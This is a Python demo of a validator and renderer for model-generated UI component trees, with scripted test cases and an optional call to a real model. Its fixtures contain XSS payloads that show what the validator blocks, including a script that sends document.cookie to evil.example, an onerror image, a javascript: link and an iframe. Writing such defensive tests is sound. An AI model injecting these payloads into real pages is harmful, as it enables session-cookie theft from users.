"""Generative UI: the model chooses components from a catalog; your code validates and renders them.

    python3 main.py            # four scripted model outputs: good, injected, unknown component, broken JSON
    python3 main.py --real     # also ask a real model (AGENT_BASE_URL / AGENT_MODEL) for a UI spec

The model never writes HTML. It writes a JSON component tree. Every node is checked against a catalog:
known component types only, typed props, actions from an allow-list, https links only, size and depth
limits. Text is always escaped when rendered. Anything that fails validation falls back to plain text,
so a bad spec degrades the answer instead of breaking (or attacking) the page. Standard library only.
"""
from __future__ import annotations

import html
import json
import os
import sys
import urllib.request

CATALOG = {
    "card":    {"props": {"title": str}, "children": True},
    "text":    {"props": {"value": str}, "children": False},
    "table":   {"props": {"columns": list, "rows": list}, "children": False},
    "stat":    {"props": {"label": str, "value": str}, "children": False},
    "button":  {"props": {"label": str, "action": str, "args": dict}, "children": False},
    "link":    {"props": {"label": str, "href": str}, "children": False},
    "row":     {"props": {}, "children": True},
}
ACTIONS = {"open_order", "start_return", "contact_support"}      # what a button may trigger
MAX_NODES, MAX_DEPTH, MAX_TEXT = 60, 5, 500


class SpecError(ValueError):
    pass


def validate(node, depth: int = 0, count: list | None = None) -> None:
    count = count if count is not None else [0]
    count[0] += 1
    if count[0] > MAX_NODES:
        raise SpecError(f"more than {MAX_NODES} components")
    if depth > MAX_DEPTH:
        raise SpecError(f"nested deeper than {MAX_DEPTH}")
    if not isinstance(node, dict) or "type" not in node:
        raise SpecError("every component needs a type")
    spec = CATALOG.get(node["type"])
    if spec is None:
        raise SpecError(f"unknown component {node['type']!r} (allowed: {', '.join(CATALOG)})")
    props = node.get("props", {})
    for key, value in props.items():
        if key not in spec["props"]:
            raise SpecError(f"{node['type']}: unknown prop {key!r}")
        if not isinstance(value, spec["props"][key]):
            raise SpecError(f"{node['type']}.{key} must be {spec['props'][key].__name__}")
        if isinstance(value, str) and len(value) > MAX_TEXT:
            raise SpecError(f"{node['type']}.{key} is longer than {MAX_TEXT} characters")
    if node["type"] == "button" and props.get("action") not in ACTIONS:
        raise SpecError(f"button action {props.get('action')!r} isn't allowed (allowed: {', '.join(sorted(ACTIONS))})")
    if node["type"] == "link" and not str(props.get("href", "")).startswith("https://"):
        raise SpecError(f"link href must start with https:// (got {str(props.get('href'))[:30]!r})")
    if node["type"] == "table":
        cols = props.get("columns", [])
        for r in props.get("rows", []):
            if not isinstance(r, list) or len(r) != len(cols):
                raise SpecError("table rows must be lists with one cell per column")
    kids = node.get("children", [])
    if kids and not spec["children"]:
        raise SpecError(f"{node['type']} can't have children")
    for child in kids:
        validate(child, depth + 1, count)


def render(node) -> str:
    e = lambda v: html.escape(str(v))
    p, kids = node.get("props", {}), "".join(render(c) for c in node.get("children", []))
    t = node["type"]
    if t == "card":
        return f'<section class="card"><h3>{e(p.get("title", ""))}</h3>{kids}</section>'
    if t == "row":
        return f'<div class="row">{kids}</div>'
    if t == "text":
        return f"<p>{e(p.get('value', ''))}</p>"
    if t == "stat":
        return f'<div class="stat"><b>{e(p["value"])}</b><span>{e(p["label"])}</span></div>'
    if t == "table":
        head = "".join(f"<th>{e(c)}</th>" for c in p["columns"])
        body = "".join("<tr>" + "".join(f"<td>{e(c)}</td>" for c in r) + "</tr>" for r in p["rows"])
        return f"<table><tr>{head}</tr>{body}</table>"
    if t == "button":
        return (f'<button data-action="{e(p["action"])}" data-args="{e(json.dumps(p.get("args", {})))}">'
                f'{e(p["label"])}</button>')
    if t == "link":
        return f'<a href="{e(p["href"])}" rel="noopener noreferrer">{e(p["label"])}</a>'
    raise SpecError(t)


def normalize(spec):
    """Fix one harmless, common shape mistake before strict validation: {"card": {"type": "card", ...}}.
    Nothing is loosened: the unwrapped tree is validated exactly like any other."""
    if isinstance(spec, dict) and "type" not in spec and len(spec) == 1:
        (key, inner), = spec.items()
        if isinstance(inner, dict) and inner.get("type") == key:
            return inner, True
    return spec, False


def ui_from_model(raw: str, fallback_text: str) -> tuple[str, str]:
    """Returns (html, status). Never raises: a bad spec becomes escaped plain text."""
    try:
        spec, fixed = normalize(json.loads(raw))
        validate(spec)
        return render(spec), "rendered" + (" (after unwrapping a top-level wrapper)" if fixed else "")
    except (json.JSONDecodeError, SpecError) as e:
        return f"<p>{html.escape(fallback_text)}</p>", f"fallback: {getattr(e, 'msg', None) or e}"


GOOD = {"type": "card", "props": {"title": "Order 1042"}, "children": [
    {"type": "row", "children": [{"type": "stat", "props": {"label": "status", "value": "Delayed"}},
                                 {"type": "stat", "props": {"label": "new delivery", "value": "Thu 3 Dec"}}]},
    {"type": "table", "props": {"columns": ["Item", "Qty", "Price"], "rows": [["Kettle", "1", "39.90"], ["Mugs", "4", "24.00"]]}},
    {"type": "row", "children": [{"type": "button", "props": {"label": "Start a return", "action": "start_return", "args": {"order": "1042"}}},
                                 {"type": "link", "props": {"label": "Delivery policy", "href": "https://example.com/delivery"}}]}]}
INJECTED = {"type": "card", "props": {"title": "Order <img src=x onerror=alert(document.cookie)>"}, "children": [
    {"type": "text", "props": {"value": "<script>fetch('https://evil.example/?c='+document.cookie)</script>"}}]}
SNEAKY = [
    ("javascript: link", {"type": "link", "props": {"label": "Track parcel", "href": "javascript:alert(1)"}}),
    ("unlisted action", {"type": "button", "props": {"label": "Close account", "action": "delete_account"}}),
    ("raw HTML component", {"type": "html", "props": {"value": "<iframe src=https://evil.example>"}}),
]
FALLBACK = "Order 1042 is delayed; the new delivery date is Thursday 3 December."


def ask_real_model(repair: str | None = None, previous: str | None = None) -> str | None:
    """One call to a real model. With `repair`, the previous output and the validation error are sent back."""
    base, model = os.environ.get("AGENT_BASE_URL"), os.environ.get("AGENT_MODEL", "llama3.2")
    if not base:
        return None
    catalog = {k: {"props": {p: t.__name__ for p, t in v["props"].items()}, "children": v["children"]} for k, v in CATALOG.items()}
    prompt = ("Reply with ONLY a JSON component tree, no prose. Components: " + json.dumps(catalog) +
              f". Allowed button actions: {sorted(ACTIONS)}. Each node: {{\"type\", \"props\", \"children\"}}. "
              "Show order 1042: status Delayed, new delivery Thu 3 Dec, items Kettle x1 39.90 and Mugs x4 24.00, "
              "and a button to start a return.")
    messages = [{"role": "user", "content": prompt}]
    if repair:
        messages += [{"role": "assistant", "content": previous},
                     {"role": "user", "content": f"That spec was rejected: {repair}. The top level must itself be one "
                                                 "component object with a \"type\". Reply with ONLY the corrected JSON."}]
    body = json.dumps({"model": model, "temperature": 0, "messages": messages}).encode()
    req = urllib.request.Request(base.rstrip("/") + "/chat/completions", data=body, headers={
        "Content-Type": "application/json", "Authorization": f"Bearer {os.environ.get('AGENT_API_KEY', 'none')}"})
    with urllib.request.urlopen(req, timeout=180) as r:
        text = json.load(r)["choices"][0]["message"]["content"].strip()
    if text.startswith("```"):
        text = text.strip("`").removeprefix("json").strip()
    return text


def demo(real: bool) -> None:
    cases = [("good spec", json.dumps(GOOD)), ("injected text", json.dumps(INJECTED))] + \
            [(label, json.dumps(spec)) for label, spec in SNEAKY] + [("broken JSON", '{"type": "card", "props": {')]
    for label, raw in cases:
        page, status = ui_from_model(raw, FALLBACK)
        print(f"{label:<20} {status}")
        print(f"    {page[:150]}{'...' if len(page) > 150 else ''}")
    if real:
        raw = ask_real_model()
        if raw is None:
            print("\n--real needs AGENT_BASE_URL and AGENT_MODEL")
            return
        for attempt in (1, 2):
            page, status = ui_from_model(raw, FALLBACK)
            print(f"\nreal model ({os.environ.get('AGENT_MODEL')}), attempt {attempt}: {status}")
            print(f"    model output: {' '.join(raw.split())[:260]}{'...' if len(raw) > 260 else ''}")
            print(f"    rendered:     {page[:200]}")
            if status.startswith("rendered"):
                break
            raw = ask_real_model(repair=status.removeprefix("fallback: "), previous=raw)


if __name__ == "__main__":
    demo("--real" in sys.argv)
